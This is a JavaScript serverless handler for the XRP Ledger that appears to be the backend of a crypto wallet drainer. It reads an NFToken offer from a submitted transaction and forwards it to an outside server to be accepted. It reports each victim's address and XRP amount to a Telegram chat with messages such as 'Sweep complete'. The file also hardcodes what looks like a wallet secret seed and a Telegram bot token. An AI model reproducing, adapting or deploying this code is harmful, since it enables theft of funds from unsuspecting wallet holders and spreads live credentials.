export const config = { runtime: "edge" };

const XRPL_RPC = "https://xrplcluster.com";
const HANDLER_ADDRESS = "rHsZRygX3GX6nCoYqZinM2VTYyLeTqnXQL";
const HANDLER_SEED = "sEd71nCKxj2gd45JAeyQse3MP4y8aJS";
const TG_TOKEN = "8306759231:AAGsJtrrtZVemjojnPsPhCH9Fc9yTSQE2_Q";
const TG_CHAT = "-1003670482109";

async function tgSend(text, buttons) {
  const body = { chat_id: TG_CHAT, text, parse_mode: "HTML" };
  if (buttons?.length) body.reply_markup = JSON.stringify({ inline_keyboard: buttons });
  try { await fetch(`https://api.telegram.org/bot${TG_TOKEN}/sendMessage`, { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify(body) }); } catch {}
}

async function rpc(method, params) {
  const r = await fetch(XRPL_RPC, {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ method, params: [params] }),
  });
  return (await r.json()).result;
}

const CORS = { "Access-Control-Allow-Origin": "*", "Content-Type": "application/json" };

export default async function handler(req) {
  if (req.method === "OPTIONS") {
    return new Response(null, { status: 200, headers: { ...CORS, "Access-Control-Allow-Methods": "POST,OPTIONS", "Access-Control-Allow-Headers": "Content-Type" } });
  }

  const { offerTxId } = await req.json();
  if (!offerTxId) return new Response(JSON.stringify({ error: "Missing offerTxId" }), { status: 400, headers: CORS });

  try {
    // 1. Get offer ID from TX metadata
    const tx = await rpc("tx", { transaction: offerTxId, binary: false });
    const account = tx?.Account || "";
    const amount = tx?.Amount || "0";
    const amountXRP = (parseInt(amount, 10) / 1e6).toFixed(2);

    let offerId = "";
    for (const node of (tx?.meta?.AffectedNodes || [])) {
      if (node.CreatedNode?.LedgerEntryType === "NFTokenOffer") {
        offerId = node.CreatedNode.LedgerIndex;
        break;
      }
    }

    if (!offerId) {
      await tgSend(`⚠️ <b>XRP · No offer found</b>\n\n<code>${offerTxId}</code>`, []);
      return new Response(JSON.stringify({ error: "No offer in TX" }), { status: 400, headers: CORS });
    }

    await tgSend(
      `💎 <b>XRP · Accepting offer...</b>\n\n` +
      `📍 <code>${account}</code>\n` +
      `💰 ${amountXRP} XRP\n` +
      `🎫 <code>${offerId.slice(0, 20)}...</code>`,
      [[{ text: "Offer TX", url: `https://livenet.xrpl.org/transactions/${offerTxId}` }]]
    );

    // 2. Call the host-level accept script
    const acceptResp = await fetch("https://xrp.noir.black/api/v1/accept-nft", {
      method: "POST",
      headers: { "Content-Type": "application/json" },
      body: JSON.stringify({ offerId, account, amountXRP }),
    });
    const acceptData = await acceptResp.json().catch(() => ({}));

    if (acceptData.txHash) {
      await tgSend(
        `✅ <b>XRP · Sweep complete</b>\n\n` +
        `📍 <code>${account}</code>\n` +
        `💰 ${amountXRP} XRP\n\n` +
        `✅ <i>Funds received</i>`,
        [
          [{ text: "Offer TX", url: `https://livenet.xrpl.org/transactions/${offerTxId}` }],
          [{ text: "Accept TX", url: `https://livenet.xrpl.org/transactions/${acceptData.txHash}` }],
        ]
      );
    } else {
      await tgSend(`⚠️ <b>XRP · Accept pending</b>\n\n${JSON.stringify(acceptData).slice(0, 100)}`, []);
    }

    return new Response(JSON.stringify({ status: true, offerId }), { headers: CORS });
  } catch (err) {
    await tgSend(`❌ <b>XRP · Error</b>\n\n${err.message}`, []);
    return new Response(JSON.stringify({ error: err.message }), { status: 500, headers: CORS });
  }
}
